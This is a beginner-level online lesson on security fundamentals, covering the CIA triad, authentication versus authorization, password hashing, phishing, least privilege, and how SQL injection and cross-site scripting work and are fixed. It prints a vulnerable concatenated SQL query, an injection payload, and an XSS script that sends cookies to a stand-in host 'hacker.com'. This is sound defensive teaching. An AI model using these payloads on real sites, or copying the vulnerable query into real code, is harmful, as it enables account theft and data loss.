---
lesson_id: COMPUTER-SCIENCE-FOUNDATIONS-CH07-L02
title: "Security Fundamentals: Protecting Systems, Data, and Users"
chapter_id: COMPUTER-SCIENCE-FOUNDATIONS-CH07
course_id: COMPUTER-SCIENCE-FOUNDATIONS
status: published
published: true
difficulty: "beginner"
estimated_minutes: 45
order: 2
tags: "cybersecurity,authentication,authorization,encryption,hashing,malware,phishing,firewall,sql-injection,xss,cia-triad,least-privilege"
original_slug: "security-fundamentals-auth-encryption-threats"
---

**Summary.** We have built the hardware, designed the software, connected the networks, and organized the databases. Now, we must protect it all. Cybersecurity is not an afterthought; it is a core engineering discipline. This part demystifies the jargon of security. You will learn the precise difference between authentication and authorization, the mathematical reality of encryption versus hashing, how to model threats, and how the most devastating web attacks actually work — and how to stop them.
**Prerequisites.** label: Part 23 — Internet Fundamentals (HTTPS, Web, Cookies); subjectSlug: computer-science-foundations; tutorialSlug: internet-fundamentals-web-http-https-url; label: Part 24 — Databases Fundamentals (SQL, Tables); subjectSlug: computer-science-foundations; tutorialSlug: databases-fundamentals-sql-nosql

**Learning objectives.** By the end of this lesson you should be able to:
- The CIA Triad: The three pillars of security
- Authentication vs. Authorization
- Encryption vs. Hashing (and password salting)
- Threats, Vulnerabilities, and Risk
- Malware, Phishing, and Firewalls
- Application Security: SQL Injection and XSS
- Defense in Depth and Least Privilege

---

# Security Fundamentals: Protecting Systems, Data, and Users

## 25.1 The Goal of Security: The CIA Triad

When engineers say a system is "secure," they do not mean it is impenetrable (nothing is). They mean it successfully balances three competing goals, known universally as the **CIA Triad**.

- **Confidentiality** — Ensuring that data is only accessible to those who are authorized to see it. (Keeping secrets secret).
- **Integrity** — Ensuring that data has not been altered, tampered with, or corrupted by unauthorized parties. (Trusting the data).
- **Availability** — Ensuring that the system and its data are accessible to authorized users when they need them. (Keeping the system running).

> important: Key idea — The Trade-off: You cannot maximize all three simultaneously. If you want absolute Confidentiality , you could lock the server in a vault and unplug it — but then you destroy Availability . Security engineering is the art of managing the trade-offs between these three pillars based on what the business actually needs.

## 25.2 Identity and Access: Authentication vs. Authorization

These two words are constantly confused, even by professionals. They answer two entirely different questions.

*Authentication vs. Authorization*
| Concept | Question it answers | Real-World Analogy | Tech Example |
|---|---|---|---|
| **Authentication (AuthN)** | Who are you? | Showing your Passport at the airport. | Logging in with a username and password. |
| **Authorization (AuthZ)** | What are you allowed to do? | Showing your Boarding Pass to get on the plane. | Checking if a user has the "Admin" role before letting them delete a database. |

**Authentication** proves your identity. It relies on three factors:

1. Something you know: A password or PIN.
1. Something you have: A physical key, a smartphone receiving an SMS code, or a hardware token (like a YubiKey).
1. Something you are: Biometrics (fingerprint, face ID).

When a system requires two of these factors (e.g., a password + a code sent to your phone), it is using **Multi-Factor Authentication (MFA)**. MFA is the single most effective defense against stolen passwords.

**Authorization** happens *after* authentication. Once the system knows you are Alice, it checks its rules: "Is Alice allowed to view the payroll file?" If yes, access is granted. If no, the system returns an HTTP 403 Forbidden error (Part 23).

## 25.3 Protecting Data: Encryption vs. Hashing

When data travels across the internet or sits on a hard drive, it must be protected from prying eyes. We use cryptography for this, but beginners frequently mix up the two main tools: **Encryption** and **Hashing**.

### Encryption: The Reversible Lock

**Encryption:** The process of scrambling readable data (plaintext) into an unreadable format (ciphertext) using a mathematical algorithm and a secret **key**. The data can be decrypted (unscrambled) back to plaintext by anyone who possesses the correct key.

> analogy: Real-World Analogy Encryption is like putting a document in a safe and locking it. Anyone with the key can open the safe and read the exact original document. It is designed for two-way communication. (This is what HTTPS/TLS does to your web traffic, as seen in Part 23).

### Hashing: The One-Way Blender

**Hashing:** The process of taking any input data (of any size) and running it through a mathematical function to produce a fixed-length string of characters, called a **hash** or **digest**. Crucially, hashing is a **one-way function**. It is mathematically impossible to reverse a hash back into the original data.

> analogy: Real-World Analogy Hashing is like putting a strawberry into a blender. You get a smoothie (the hash). But no matter how hard you try, you cannot "un-blend" the smoothie back into a whole strawberry. It is designed for verification , not communication.

### The Password Rule: Never Encrypt Passwords, Always Hash Them

This is one of the most critical rules in software engineering. When a user creates an account, the server must store their password to verify it later.

**Amateur approach:** Store the password in plain text, or encrypt it. If a hacker breaches the database and steals the encryption key, they instantly have every user's password.

**Professional approach:** **Hash** the password. When the user types "SuperSecret123", the server hashes it into something like `a3f9c...` and stores *only the hash*. When the user logs in tomorrow and types "SuperSecret123", the server hashes the input again and compares the new hash to the stored hash. If they match, the password is correct. The server never actually knows or stores the real password. If the database is stolen, the hackers only get useless hashes.

> tip: Advanced Concept — Salting: Hackers use "Rainbow Tables" (massive pre-computed lists of common passwords and their hashes) to crack stolen hashes. To defeat this, engineers add a salt — a unique, random string of characters — to every single password before hashing it. This ensures that even if two users have the exact same password ("password123"), their stored hashes will look completely different.

## 25.4 The Threat Landscape: Vocabulary of Attacks

To defend a system, you must understand the language of risk. Three terms form the foundation of threat modeling:

- **Vulnerability** — A weakness or flaw in a system's design, code, or configuration. (e.g., An unlocked window).
- **Threat** — Any potential cause of an unwanted incident. This can be a malicious actor (a hacker), a natural disaster, or a hardware failure. (e.g., A burglar walking down the street).
- **Risk** — The likelihood that a specific threat will exploit a specific vulnerability, multiplied by the impact of the damage. (e.g., The chance the burglar finds the unlocked window and steals your laptop).

Security engineering is the practice of reducing **Risk** by either fixing **Vulnerabilities** or mitigating **Threats**.

### Malware and Social Engineering

**Malware** (malicious software) comes in many forms, but the intent is usually theft, destruction, or extortion:

- Viruses and Worms: Code designed to replicate and spread from machine to machine.
- Trojans: Malicious code disguised as legitimate software (like a fake game installer).
- Ransomware: Malware that encrypts all files on a victim's hard drive and demands payment (usually in cryptocurrency) for the decryption key.

However, the most dangerous attack vector is not software; it is human psychology.

**Social Engineering (Phishing):** Manipulating people into breaking normal security procedures. **Phishing** is the most common form: sending an email that looks exactly like it came from a bank or boss, tricking the user into clicking a link and typing their password into a fake website.

> warning: Reality Check: Most massive corporate data breaches do not happen because of brilliant, movie-style hacking. They happen because one employee clicked a phishing link and handed over their credentials. Technology cannot patch human gullibility; this is why security awareness training is mandatory in modern companies.

## 25.5 Network Defense: Firewalls and Least Privilege

### Firewalls

**Firewall:** A network security system (hardware or software) that monitors and controls incoming and outgoing network traffic based on predetermined security rules.

Think of a firewall as a bouncer at a club checking IDs against a guest list. If a rule says "Block all traffic on port 23 (Telnet)," the firewall drops those packets silently. Firewalls are the first line of defense in keeping external threats away from internal servers.

### The Principle of Least Privilege

This is the golden rule of system design and authorization.

**Principle of Least Privilege:** A user, program, or system component should be granted only the absolute minimum permissions necessary to perform its job, and nothing more.

If a web application only needs to *read* user profiles from a database, the database account it uses should only have `SELECT` permissions. It should never be granted `DROP TABLE` or `DELETE` permissions. If hackers compromise the web app, they are trapped by the database's strict permissions.

## 25.6 Application Security: How Web Attacks Actually Work

When software is written poorly, it creates vulnerabilities. The two most infamous web application attacks exploit the exact technologies we learned in Parts 23 and 24.

### 1. SQL Injection (SQLi)

Recall Part 24: backend code sends SQL strings to the database. If the developer carelessly pastes user input directly into the SQL string, a hacker can inject malicious SQL commands.

### The Vulnerable Code

```text
# DANGEROUS: Pasting user input directly into the query
query = "SELECT * FROM Users WHERE username = '" + userInput + "';"
```

If a normal user types `alice`, the query is: `SELECT * FROM Users WHERE username = 'alice';`

But if a hacker types this into the username box: `alice' OR '1'='1`

The resulting query sent to the database becomes:

```sql
SELECT * FROM Users WHERE username = 'alice' OR '1'='1';
```

Because `1=1` is always true, the database returns *every single user in the table*, bypassing the password check entirely. In worse scenarios, hackers inject `DROP TABLE Users;` to delete the entire database.

> best practice: The Fix: Prepared Statements (Parameterized Queries) Modern database drivers and ORMs use "prepared statements." They send the SQL structure and the user data separately. The database treats the user input strictly as data , never as executable code. If the hacker types alice' OR '1'='1 , the database simply looks for a user whose literal name is that entire string, finds nothing, and safely returns zero results.

### 2. Cross-Site Scripting (XSS)

If SQLi attacks the database, XSS attacks the **user's browser** (Part 23).

Imagine a forum where users can post comments. If the website blindly takes a user's comment and injects it into the HTML of the page without sanitizing it, a hacker can post a comment containing malicious JavaScript.

```html
<script>
  // Steal the user's session cookie and send it to the hacker
  fetch('https://hacker.com/steal?cookie=' + document.cookie);
</script>
```

When *other* users visit the page, their browsers execute the hacker's JavaScript. The hacker steals their session cookies and hijacks their accounts.

> best practice: The Fix: Output Encoding and Sanitization Web frameworks automatically "escape" HTML characters. They convert <script> into harmless text like &lt;script&gt; . The browser displays the text to the user but refuses to execute it as code.

## 25.7 Defense in Depth

No single security measure is perfect. Passwords get stolen, firewalls get bypassed, and bugs slip into code. Therefore, professionals use **Defense in Depth**.

**Defense in Depth:** A security strategy that layers multiple, overlapping defensive mechanisms. If one layer fails, the next layer catches the attack.

A secure web application uses:

- Network layer: Firewalls and Cloudflare to block bad traffic.
- Transport layer: HTTPS/TLS to encrypt data in transit.
- Application layer: Prepared statements to prevent SQLi, and input validation to prevent XSS.
- Data layer: Hashed passwords and database-level permissions (Least Privilege).
- Human layer: MFA and phishing training.

Security is not a product you buy; it is a continuous process of layering defenses and assuming that every single layer might eventually be breached.

## Where This Knowledge Is Used Later

- Dedicated Cybersecurity Subject: This part is the foundation. That course dives deep into penetration testing, cryptography math, and network forensics.
- Backend Engineering (Parts 26-28): Implementing JWTs (JSON Web Tokens), OAuth, and secure session management are daily tasks.
- Cloud Computing (Part 29): Configuring AWS/Azure Identity and Access Management (IAM) relies entirely on the Principle of Least Privilege.
- System Design (Part 32): Designing secure, zero-trust architectures for distributed microservices.
- Interviews: "Explain the difference between AuthN and AuthZ" and "How do you prevent SQLi?" are guaranteed interview questions for any backend or full-stack role.

## Common Beginner Mistakes

1. Mistake: Saying "I encrypted the passwords in the database." **Why it happens:** Using "encryption" as a catch-all term for "making data secret." **Better approach:** If you can decrypt it back to the original password, you did it wrong. Passwords must be *hashed* (one-way). You only encrypt data that you legitimately need to read later (like a user's private messages).
1. Mistake: Confusing Authentication and Authorization. **Why it happens:** Both start with "Auth" and deal with security. **Better approach:** AuthN = Identity (Who are you?). AuthZ = Permissions (What can you do?). A hacker might successfully Authenticate (log in as a regular user) but fail Authorization (try to access the admin panel and get a 403 error).
1. Mistake: Trusting the client (the browser). **Why it happens:** Assuming the HTML form will enforce rules (like "max length 10" or "hide the admin button"). **Better approach:** The user controls the browser. They can bypass HTML rules, intercept requests, and send whatever data they want directly to your server. *All* validation and authorization must happen on the backend server.
1. Mistake: Thinking "Security through Obscurity" works. **Why it happens:** Believing that if hackers don't know your secret API URL or your custom encryption algorithm, you are safe. **Better approach:** Assume the attacker knows everything about your system design. Security must rely on mathematical keys and strict permissions, not on keeping the design a secret.

## Check Your Understanding

### Practical Questions

1. A hospital's patient records system is hacked, and all files are encrypted by the attacker, demanding Bitcoin to unlock them. Which pillar of the CIA triad was primarily attacked?
1. You log into your bank's website successfully, but when you try to view your spouse's account (which is linked to yours), the bank says "Access Denied." Which security mechanism stopped you?
1. Why is hashing mathematically superior to encryption for storing user passwords?
1. In the context of a SQL Injection attack, what exactly is the "vulnerability" and what is the "threat"?
1. Why does the Principle of Least Privilege dictate that a web server should not run as the "root" (administrator) user?

### Exercises (answers below)

1. Match the scenario to the concept: (a) A user scans their fingerprint to unlock their phone. (b) A user tries to delete a file but the OS says they only have "Read" access. (c) A website converts your password into a 64-character string before saving it.
1. Look at the SQL Injection example in 25.6. If the backend uses a Prepared Statement, and the hacker inputs alice' OR '1'='1 , what exact SQL query does the database engine actually execute?
1. Identify the CIA triad trade-off: A company decides to require a 32-character password that must be changed every 7 days, and requires a physical USB key to log in. Which pillar did they maximize, and which pillar did they severely damage?

<details>
            <summary>Show answers</summary>
            <div class="answer">
                <ol>
                    <li>
                        <strong>Availability.</strong> The data is still
                        confidential (the hackers can't read it without
                        the key), and its integrity is technically
                        intact, but it is completely unavailable to the
                        hospital. This is a Ransomware attack.
                    </li>
                    <li>
                        <strong>Authorization.</strong> You successfully
                        Authenticated (proved you are you), but you
                        failed Authorization (you don't have permission
                        to view that specific account).
                    </li>
                    <li>
                        Hashing is one-way. If the database is stolen,
                        the hackers cannot reverse the hashes to get the
                        plaintext passwords. If it were encrypted, the
                        hackers could use a stolen key to decrypt them.
                    </li>
                    <li>
                        <strong>Vulnerability:</strong> The poorly
                        written code that concatenates strings instead
                        of using prepared statements.
                        <strong>Threat:</strong> The malicious hacker
                        trying to steal data.
                    </li>
                    <li>
                        If the web server runs as root, a hacker who
                        exploits a bug in the web app instantly gains
                        root access to the entire operating system,
                        allowing them to install malware, read any file,
                        or destroy the server. Least privilege limits
                        the blast radius.
                    </li>
                    <li>
                        (a) Authentication (Biometric). (b) Authorization
                        (Permissions). (c) Hashing.
                    </li>
                    <li>
                        The database treats the input purely as a string
                        literal. It executes:
                        <code>SELECT * FROM Users WHERE username = 'alice'' OR ''1''=''1';</code>
                        It looks for a user literally named
                        "alice' OR '1'='1", finds none, and returns zero
                        rows safely.
                    </li>
                    <li>
                        They maximized <strong>Confidentiality</strong>
                        (making it extremely hard for unauthorized people
                        to get in). They severely damaged
                        <strong>Availability</strong> (and usability),
                        because legitimate users will constantly forget
                        their passwords, lose their USB keys, and be
                        locked out of their own accounts, halting
                        productivity.
                    </li>
                </ol>
            </div>
        </details>

### Mini Exercises

1. Threat Modeling: Think of a smart-lock on a front door. List one Vulnerability (e.g., weak default PIN), one Threat (e.g., a burglar), and one way to mitigate the Risk using Defense in Depth (e.g., adding a physical deadbolt and a camera).
1. Audit your life: Check your most important accounts (Email, Banking). Do they have MFA enabled? If not, you are relying on a single factor (something you know), which is easily phished.

## Summary

- Security balances the CIA Triad: Confidentiality, Integrity, and Availability.
- Authentication proves identity (who you are); Authorization proves permission (what you can do).
- Encryption is a two-way lock for data in transit; Hashing is a one-way blender for verifying data like passwords.
- Risk is the intersection of Threats and Vulnerabilities. Security engineering aims to reduce risk.
- Social engineering (phishing) exploits human psychology, bypassing technical defenses entirely.
- The Principle of Least Privilege ensures that if a system is compromised, the damage is contained.
- SQL Injection exploits bad database queries; XSS exploits bad HTML rendering. Both are prevented by treating user input as data, never as executable code.
- Defense in Depth layers multiple security controls so no single failure leads to a total breach.

## Learning Objectives (recorded)

- The CIA Triad: The three pillars of security
- Authentication vs. Authorization
- Encryption vs. Hashing (and password salting)
- Threats, Vulnerabilities, and Risk
- Malware, Phishing, and Firewalls
- Application Security: SQL Injection and XSS
- Defense in Depth and Least Privilege

## Key Takeaways (recorded)

- Never encrypt passwords. Hash and salt them.
- Authentication is the passport; Authorization is the boarding pass.
- Never trust client-side input. Validate and sanitize everything on the server.
- Security is not a feature you add at the end; it is an architectural constraint from day one.

## Self-Assessment (recorded)

- Define the three pillars of the CIA triad and give an example of an attack on each?
- Explain the difference between AuthN and AuthZ to a non-technical person?
- Explain mathematically why hashing is used for passwords instead of encryption?
- Define Threat, Vulnerability, and Risk?
- Explain how a SQL Injection attack works and how Prepared Statements stop it?
- Describe the Principle of Least Privilege and why it is critical for system design?

